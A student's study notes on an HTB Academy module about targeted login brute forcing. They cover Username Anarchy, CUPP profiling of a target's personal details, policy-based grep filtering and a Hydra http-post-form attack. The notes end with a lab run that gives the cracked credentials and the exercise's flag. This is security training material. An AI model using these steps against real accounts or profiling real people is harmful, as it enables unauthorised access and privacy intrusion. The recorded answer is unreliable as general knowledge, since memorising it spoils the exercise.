# Custom Wordlists: Study Notes

> Source: HTB Academy, Login Brute Forcing (Custom Wordlists)
> Status: first pass. See the "To Work On" section at the bottom.

---

## 1. Why Custom Wordlists?

- Pre-made wordlists (`rockyou`, SecLists) are **broad** — they cast a wide net but can be **inefficient** against a specific individual/organization.
- Example: targeting "Thomas Edison" at his workplace with a generic 10-million-username list is unlikely to hit his actual **company-specific** username format.
- **Custom wordlists** are tailored to the target using gathered intelligence (social media, company directories, leaks) → far **higher efficiency and success rate** than generic lists.

---

## 2. Username Anarchy (Username Generation)

### The Problem
- Even a simple name like "Jane Smith" has **huge username variation potential**: nicknames, birth year, hobbies, leetspeak, fandom references, etc.
  - Examples: `janemarie`, `smithj87`, `j4n3`, `potterheadjane`

### The Tool
- **Username Anarchy**: generates a wide, systematic range of username permutations from a first/last name.

### Example plugin outputs (for "Anna Key")
| Plugin | Example |
|---|---|
| `first` | anna |
| `firstlast` | annakey |
| `first.last` | anna.key |
| `firstl` | annak |
| `f.last` | a.key |
| `flast` | akey |
| `lfirst` | kanna |
| `l.first` | k.anna |
| `lastf` | keya |
| `last` | key |
| `last.first` | key.anna |
| `FLast` | AKey |
| `first1` | anna0, anna1, anna2 |
| `fl` | ak |
| `FirstLast` | AnnaKey |
| `First.Last` | Anna.Key |

### Installation
```bash
sudo apt install ruby -y
git clone https://github.com/urbanadventurer/username-anarchy.git
cd username-anarchy
```

### Usage
```bash
./username-anarchy Jane Smith > jane_smith_usernames.txt
```

### Output includes
- Basic combos: `janesmith`, `smithjane`, `jane.smith`, `j.smith`
- Initials: `js`, `j.s.`, `s.j.`
- ...and many more systematic variants

---

## 3. CUPP (Common User Passwords Profiler)

### Purpose
- Generates a **highly personalized password wordlist** from intelligence gathered about a specific target.
- Effectiveness = directly proportional to **depth of OSINT (open-source intelligence)** fed into it.

### Where to gather target intelligence (OSINT sources)

| Source | What it can reveal |
|---|---|
| **Social Media** | Birthdays, pet names, quotes, travel, relationships |
| **Company Websites** | Name, position, professional bio |
| **Public Records** | Address, family, property, legal history (jurisdiction-dependent) |
| **News Articles / Blogs** | Interests, achievements, affiliations |

### Example target profile: Jane Smith

| Field | Details |
|---|---|
| Name | Jane Smith |
| Nickname | Janey |
| Birthdate | December 11, 1990 |
| Relationship Status | In a relationship with Jim |
| Partner's Name | Jim (Jimbo) |
| Partner's Birthdate | December 12, 1990 |
| Pet | Spot |
| Company | AHI |
| Interests | Hackers, Pizza, Golf, Horses |
| Favorite Color | Blue |

### Password mutation types CUPP generates
| Technique | Example |
|---|---|
| Original & capitalized | jane, Jane |
| Reversed strings | enaj, enaJ |
| Birthdate variations | jane1994, smith2708 |
| Concatenations | janesmith, smithjane |
| Appending special characters | jane!, smith@ |
| Appending numbers | jane123, smith2024 |
| Leetspeak substitutions | j4n3, 5m1th |
| Combined mutations | Jane1994!, smith2708@ |

### Installation
```bash
sudo apt install cupp -y
# Often pre-installed on Pwnbox
```

### Running CUPP interactively
```bash
cupp -i
```

Prompts to fill in:
- First name, surname, nickname, birthdate
- Partner's name, nickname, birthdate
- Child's name/nickname/birthdate (optional)
- Pet's name, company name
- Optional keywords (comma-separated)
- Whether to append special chars
- Whether to append random numbers
- Leet mode on/off

### Example result
```
[+] Saving dictionary to jane.txt, counting 46790 words.
```

---

## 4. Filtering CUPP Output Against a Password Policy

### Scenario
Jane's company (AHI) enforces this policy:
- Minimum length: **6 characters**
- Must include:
  - At least 1 uppercase letter
  - At least 1 lowercase letter
  - At least 1 number
  - At least **2** special characters (from `!@#$%^&*`)

### Filtering command (chained `grep`)
```bash
grep -E '^.{6,}$' jane.txt | grep -E '[A-Z]' | grep -E '[a-z]' | grep -E '[0-9]' | grep -E '([!@#$%^&*].*){2,}' > jane-filtered.txt
```

### Regex breakdown

| Stage | Regex | Checks for |
|---|---|---|
| 1 | `^.{6,}$` | Minimum 6 characters |
| 2 | `[A-Z]` | At least one uppercase letter |
| 3 | `[a-z]` | At least one lowercase letter |
| 4 | `[0-9]` | At least one number |
| 5 | `([!@#$%^&*].*){2,}` | At least **two** special characters from the given set |

### Result
- Narrowed from ~46,790 passwords → **~7,900** matching the full policy.
- Same chained-`grep` pattern used in the **Hybrid Attacks** section, just with an extra special-character-count condition.

---

## 5. Putting It Together: Hydra with Custom Lists

### Command
```bash
hydra -L jane_smith_usernames.txt -P jane-filtered.txt IP -s PORT -f http-post-form "/:username=^USER^&password=^PASS^:Invalid credentials"
```

### Breakdown

| Flag | Meaning |
|---|---|
| `-L jane_smith_usernames.txt` | Custom usernames from Username Anarchy |
| `-P jane-filtered.txt` | Custom, policy-filtered passwords from CUPP |
| `IP` / `-s PORT` | Target address and port |
| `-f` | Stop after first success |
| `http-post-form "..."` | Same condition-string format from the Login Forms section |

### Example output
```
[DATA] max 16 tasks per 1 server, overall 16 tasks, 655060 login tries (l:14/p:46790), ~40942 tries per task
[DATA] attacking http-post-form://IP:PORT/:username=^USER^&password=^PASS^:Invalid credentials
[PORT][http-post-form] host: IP   login: ...   password: ...
[STATUS] attack finished for IP (valid pair found)
1 of 1 target successfully completed, 1 valid password found
```

> Notice: this run used the **unfiltered count (46790)** in its login-tries math in the output example, even though a filtered list (`jane-filtered.txt`, ~7900) was generated — worth double-checking which file is actually passed to `-P` when replicating this, since using the filtered list would cut total attempts dramatically.

---

## 6. Full Workflow Summary

```
1. Gather OSINT on target (social media, company site, public records, news)
          ↓
2. Generate usernames → Username Anarchy (first/last name permutations)
          ↓
3. Generate passwords → CUPP (profile-based personalized wordlist)
          ↓
4. Filter password list against known policy → grep chain
          ↓
5. Run Hydra/Medusa with custom username + filtered password lists
          ↓
6. Crack the login
```

---

## 7. Connecting to Earlier Sections

- Chained `grep -E` filtering technique is the **same pattern from Hybrid Attacks** (policy-based wordlist filtering), just with an added special-character-count condition.
- `http-post-form` condition string syntax is identical to the **Login Forms** section (`F=Invalid credentials`).
- This section effectively **combines**: Hybrid Attacks (policy filtering) + Dictionary Attacks (wordlist concept) + Hydra (execution) into one realistic, targeted workflow.

---

## 8. Key Terms (Glossary)

- **OSINT (Open-Source Intelligence)**: publicly available information gathered about a target
- **Username Anarchy**: tool that systematically generates username permutations from a name
- **CUPP**: tool that generates personalized password wordlists from a target profile
- **Leetspeak**: replacing letters with visually similar numbers/symbols (e.g. `e`→`3`, `a`→`4`)
- **Policy-filtered wordlist**: a wordlist narrowed with regex/grep to match a target's known password rules

---

## 9. To Work On

- [ ] Install Username Anarchy and CUPP in my lab environment
- [ ] Build a mock OSINT profile for a fictional target and run both tools against it
- [ ] Practice writing the grep filter chain from scratch for a custom policy (e.g. 2 special chars) without copying it
- [ ] Double-check: in my own runs, confirm which file (`jane.txt` vs `jane-filtered.txt`) actually gets passed to `-P` and compare attempt counts/timing
- [ ] Combine Username Anarchy + CUPP output with Hydra against the HTB lab instance and capture the flag
- [ ] Research real-world OSINT gathering techniques and tools (future topic — stay within legal/ethical bounds)

## 10. My Notes

Question 1
After successfully brute-forcing, and then logging into the target, what is the full flag you find?

> ./username-anarchy Jane Smith > jane_smith_usernames.txt
> cupp -i
> First Name: Jane
> Surname: Smith
> Nickname: Janey
> Birthdate (DDMMYYYY): 11121990


> Partners) name: Jim
> Partners) nickname: Jimbo
> Partners) birthdate (DDMMYYYY): 12121990


> Child's name: 
> Child's nickname: 
> Child's birthdate (DDMMYYYY): 


> Pet's name: Spot
> Company name: AHI


> Do you want to add some key words about the victim? Y/[N]: y
> Please enter the words, separated by comma. [i.e. hacker,juice,black], spaces will be removed: hacker,blue
> Do you want to add special chars at the end of words? Y/[N]: y
> Do you want to add some random numbers at the end of words? Y/[N]:y
> Leet mode? (i.e. leet = 1337) Y/[N]: y

[+] Now making a dictionary...
[+] Sorting list and removing duplicates...
[+] Saving dictionary to jane.txt, counting 46790 words.
[+] Now load your pistolero with jane.txt and shoot! Good luck!

> grep -E '^.{6,}$' jane.txt | grep -E '[A-Z]' | grep -E '[a-z]' | grep -E '[0-9]' | grep -E '([!@#$%^&*].*){2,}' > jane-filtered.txt
> hydra -L jane_smith_usernames.txt -P jane-filtered.txt 154.57.164.69 -s 43623 -f http-post-form "/:username=^USER^&password=^PASS^:Invalid credentials"
[43623][http-post-form] host: 154.57.164.69   login: jane   password: 3n4J!!

answer: HTB{W3b_L0gin_Brut3F0rc3_Cu5t0m}